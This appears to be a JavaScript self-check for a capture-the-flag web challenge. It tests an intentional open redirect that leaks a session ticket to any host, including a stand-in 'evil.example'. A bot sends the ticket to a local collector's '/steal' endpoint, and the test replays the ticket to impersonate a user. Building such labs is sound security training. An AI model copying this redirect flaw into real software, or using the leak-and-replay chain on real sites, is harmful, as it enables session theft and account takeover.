// Self-check: open redirect with ticket leak, collector capture, live bot
// (manual redirect following, origin-locked), and ticket reuse -> impact.
import assert from "node:assert/strict";
import { createTourismServer } from "../app/server.js";
import { createCollectorServer } from "../collector/server.js";
import { visit } from "../bot/bot.js";

const FLAG = "RP{vice-tourism_k1_selftest}";
const events = [];
const listen = (s) => new Promise((r) => s.listen(0, "127.0.0.1", () => r(`http://127.0.0.1:${s.address().port}`)));
const collector = createCollectorServer();
const attackerUrl = await listen(collector);
const app = createTourismServer({
  getFlag: () => FLAG,
  collectorUrl: attackerUrl,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
const appUrl = await listen(app);
const req = (p, o = {}) => fetch(appUrl + p, { redirect: "manual", ...o });
const post = (p, f, cookie) =>
  req(p, { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded", ...(cookie ? { cookie } : {}) }, body: new URLSearchParams(f).toString() });

try {
  assert.equal((await req("/health")).status, 200);

  // anonymous: redirect works but carries no ticket
  const anon = await req("/go?next=" + encodeURIComponent("http://evil.example/x"));
  assert.equal(anon.status, 302);
  assert.equal(anon.headers.get("location"), "http://evil.example/x");

  // signed-in demo visitor: ticket appended, to ANY host (the vulnerability)
  const login = await post("/login", { email: "visitor@example.vc", password: "visit1986" });
  const cookie = login.headers.get("set-cookie").split(";")[0];
  const mine = await req("/go?next=" + encodeURIComponent("http://evil.example/x"), { headers: { cookie } });
  const loc = new URL(mine.headers.get("location"));
  assert.equal(loc.host, "evil.example");
  assert.ok(loc.searchParams.get("ticket"), "ticket must leak to arbitrary host");

  // report -> queue
  const link = `/go?next=${encodeURIComponent(attackerUrl + "/steal")}`;
  await post("/report", { url: appUrl + link });
  const q = await (await req("/internal/queue")).json();
  assert.equal(q.pending.length, 1);

  // live bot: follows /go -> attacker box with the agent ticket
  const r = await visit(appUrl + link, { appUrl, attackerUrl, session: FLAG });
  assert.equal(r.ok, true);
  const leaked = collector.captured.find((c) => c.query.ticket === FLAG);
  assert.ok(leaked, "attacker box did not receive the agent ticket");
  assert.match(await (await req("/attacker-console")).text(), /RP\{vice-tourism_k1_selftest\}/);

  // bot never leaves the lab: off-lab redirect is blocked, off-site report refused
  const off = await visit(`/go?next=${encodeURIComponent("http://evil.example/x")}`, { appUrl, attackerUrl, session: FLAG });
  assert.ok(off.trail.some((t) => t.blocked), "off-lab redirect must be blocked");
  assert.equal((await visit("http://evil.example/go", { appUrl, attackerUrl, session: FLAG })).ok, false);

  // impact: ticket reuse
  assert.equal(events.length, 0);
  const me = await req(`/me?ticket=${encodeURIComponent(FLAG)}`);
  assert.equal(me.status, 200);
  assert.match(await me.text(), /Maria Santos/);
  assert.equal(events.filter((e) => e.event === "impact.proven").length, 1);

  console.log("OK: vice-tourism self-check passed (incl. live bot)");
} finally {
  app.close();
  collector.close();
}
